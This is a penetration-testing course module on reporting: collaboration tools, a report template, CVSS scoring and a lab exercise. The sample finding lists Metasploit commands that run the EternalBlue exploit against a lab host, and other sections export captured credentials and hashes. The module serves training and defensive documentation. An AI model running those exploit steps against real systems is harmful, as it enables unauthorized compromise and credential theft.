# 14 — Reporting and Documentation

A penetration test without a report delivers no value. This module covers how to document findings, classify vulnerabilities, write professional reports, and communicate risk to both technical teams and executives.

---

## OSI Layer Context

Documentation captures findings from every layer:

| Layer | What to Document |
|-------|-----------------|
| **L7 Application** | Web vulns, CVEs, exploitation steps, app misconfigs |
| **L6 Presentation** | TLS/SSL weaknesses, cipher suites, certificate issues |
| **L5 Session** | Session management flaws, cookie security |
| **L4 Transport** | Open ports, service versions, firewall gaps |
| **L3 Network** | IP exposure, routing misconfigs, subnets reached |
| **L2 Data Link** | Switch misconfigs, ARP/MAC findings |
| **L1 Physical** | Physical access observations, cable security |

---

## Logical Order

```
1. During the test: take notes and screenshots continuously
2. After each finding: record the full exploit chain (steps to reproduce)
3. Draft executive summary: business risk in plain language
4. Draft technical findings: CVE IDs, CVSS scores, evidence, remediation
5. Peer review the report
6. Deliver securely to client (encrypted PDF or secure portal)
7. Schedule debrief meeting
8. Re-test after remediation
```

---

## Tools

### Dradis — Collaborative Reporting Platform

```bash
# Install / start
sudo apt install dradis -y
sudo dradis start

# Access: http://localhost:3000
# Default setup: set password on first visit

# Workflow:
# 1. New project → add nodes (hosts, services)
# 2. Import Nmap XML: Plugins → Nmap → import /tmp/scan_results.xml
# 3. Import Metasploit: Plugins → Metasploit → auto-sync
# 4. Import Burp XML: Plugins → Burp Suite
# 5. Add manual findings: Issue node → new evidence
# 6. Generate report: Reports → choose template (PDF/Word/HTML)
```

**Value:** Centralizes all tool output; enables team collaboration; structured report generation

---

### Faraday — Collaborative Pentest IDE

```bash
# Install
sudo apt install faraday -y
sudo faraday-manage initdb
faraday-server &     # start backend
faraday-client       # start GUI

# Web UI: http://localhost:5985

# Features:
# - Auto-import from: Nmap, Metasploit, Burp, Nessus, OpenVAS, Nikto
# - Real-time collaboration for teams
# - Vulnerability tracker with status (Open/Risk Accepted/Closed)
# - Report export
```

---

### CherryTree — Hierarchical Notes

```bash
# Launch
cherrytree

# Structure your engagement notes:
# Root
# ├── Engagement Info (scope, dates, contacts)
# ├── 01-Recon (WHOIS, DNS, Shodan output)
# ├── 02-Scanning (Nmap output)
# ├── 03-Exploitation (steps, screenshots, shell output)
# ├── 04-Post-Exploitation
# └── 05-Findings (each vulnerability as a node)

# Export to PDF/HTML for delivery
```

---

### Metasploit Reporting

```bash
msfconsole

# After completing engagement:
db_export -f xml /tmp/msf_report.xml    # full XML export
db_export -f pwdump /tmp/hashes.txt     # cracked hashes only

# Hosts discovered
hosts

# Services
services

# Vulnerabilities confirmed
vulns

# Credentials captured
creds

# Loot (files downloaded)
loot
```

---

### Screenshot Tools

```bash
# scrot — CLI screenshot
sudo apt install scrot -y
scrot /tmp/evidence_$(date +%Y%m%d_%H%M%S).png
scrot -s /tmp/selection.png   # select region

# gnome-screenshot
gnome-screenshot -a -f /tmp/evidence.png

# flameshot (best GUI tool)
sudo apt install flameshot -y
flameshot gui     # annotate, highlight, blur before saving

# From Meterpreter (remote desktop screenshot)
screenshot
# → saves to /tmp/screenshot_xxxx.jpeg
```

---

## Report Structure Template

```markdown
# Penetration Test Report
**Client:** Example Corp  
**Test Period:** 2026-12-01 to 2026-12-05  
**Classification:** CONFIDENTIAL  
**Report Version:** 1.0  

---

## Executive Summary
Brief (1 page) business-language description:
- What was tested
- Overall risk rating (Critical/High/Medium/Low)
- Key findings (top 3)
- Recommended immediate actions

---

## Scope
- In-scope IPs/domains/applications
- Out-of-scope systems
- Rules of engagement

---

## Methodology
- Framework: PTES / OWASP Testing Guide / NIST SP 800-115
- Phases followed: Recon → Scanning → Exploitation → Post-Exploitation

---

## Findings

### Finding 001 — EternalBlue (MS17-010) Remote Code Execution
**Severity:** Critical  
**CVSS Score:** 9.8  
**CVE:** CVE-2017-0144  
**Affected System:** 192.168.56.102 (Windows 7 SP1)  
**OSI Layer:** L7 (SMB application protocol)

**Description:**
The target is running an unpatched version of Windows 7 vulnerable to MS17-010...

**Evidence:**
[Screenshot of Meterpreter session]
[Nmap NSE output confirming vulnerability]

**Steps to Reproduce:**
1. `nmap --script smb-vuln-ms17-010 192.168.56.102`
2. `msfconsole -q`
3. `use exploit/windows/smb/ms17_010_eternalblue`
4. `set RHOSTS 192.168.56.102; set LHOST 192.168.56.1; run`

**Impact:**
Unauthenticated remote code execution as SYSTEM. Full system compromise.

**Remediation:**
Apply Microsoft Security Bulletin MS17-010 immediately.
Isolate affected systems until patched.
Block SMB (TCP 445) at the perimeter firewall.

---

### Finding 002 — Weak SSH Credentials
**Severity:** High  
**CVSS Score:** 7.5  
**Affected System:** 192.168.56.102 (OpenSSH 4.7)  
**OSI Layer:** L7 (SSH)

[Continue same structure...]

---

## Risk Rating Matrix
| Finding | Severity | CVSS | Exploitability | Remediation Priority |
|---------|----------|------|----------------|----------------------|
| MS17-010 EternalBlue | Critical | 9.8 | Easy | Immediate |
| Weak SSH creds | High | 7.5 | Easy | Within 7 days |
| SSL/TLS weak cipher | Medium | 5.9 | Medium | Within 30 days |
| Missing security headers | Low | 3.1 | Hard | Within 90 days |

---

## Remediation Plan
Prioritized list with:
- Action required
- System owner
- Target remediation date
- Re-test date

---

## Appendices
- A: Raw Nmap Output
- B: Screenshot Evidence
- C: Metasploit Session Logs
- D: Cracked Credential List (hashed, delivered separately)
```

---

## CVSS 3.1 Quick Reference

```
Score Range → Severity
0.0         → None
0.1–3.9     → Low
4.0–6.9     → Medium
7.0–8.9     → High
9.0–10.0    → Critical

Base score factors:
- Attack Vector: Network / Adjacent / Local / Physical
- Attack Complexity: Low / High
- Privileges Required: None / Low / High
- User Interaction: None / Required
- Scope: Changed / Unchanged
- CIA Impact: None / Low / High each

Use calculator: https://www.first.org/cvss/calculator/3.1
```

---

## Hands-On Lab Scenario

**After completing lab exercises in modules 01–12:**

```bash
# Step 1 — Export Metasploit data
msfconsole
hosts -o /tmp/hosts.csv
services -o /tmp/services.csv
vulns -o /tmp/vulns.csv
creds -o /tmp/creds.csv

# Step 2 — Import Nmap XML into Dradis
# Start Dradis, create project "Metasploitable2 Lab"
sudo dradis start
# Browser → localhost:3000 → import /tmp/scan_results.xml

# Step 3 — Add manual findings
# For each CVE found: add evidence screenshots, reproduction steps, CVSS score

# Step 4 — Generate report
# Dradis → Reports → Export → PDF

# Step 5 — Write executive summary
# "During the lab engagement against Metasploitable2, 
#  X critical, Y high, Z medium vulnerabilities were identified.
#  The most severe finding was an unpatched vsftpd backdoor 
#  allowing unauthenticated RCE..."

# Step 6 — Hash the report (integrity / non-repudiation)
sha256sum pentest_report_v1.pdf > pentest_report_v1.pdf.sha256
```

---

## Security Weaknesses in Reporting Itself

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Unencrypted report delivery | Report leaks — attacker gets roadmap | Encrypted PDF or secure delivery portal |
| No CVSS scoring | Clients don't know what to fix first | Always score with CVSS 3.1 |
| Missing remediation steps | Client can't act on findings | Every finding must have specific, actionable remediation |
| No re-test clause | Vulnerabilities may persist unchecked | Schedule verification scan 30 days after delivery |
| Screenshots without context | Evidence unclear | Annotate every screenshot with tool, date, finding reference |
| Report stored insecurely | Disclosure of client vulnerabilities | Encrypt at rest; need-to-know access only |
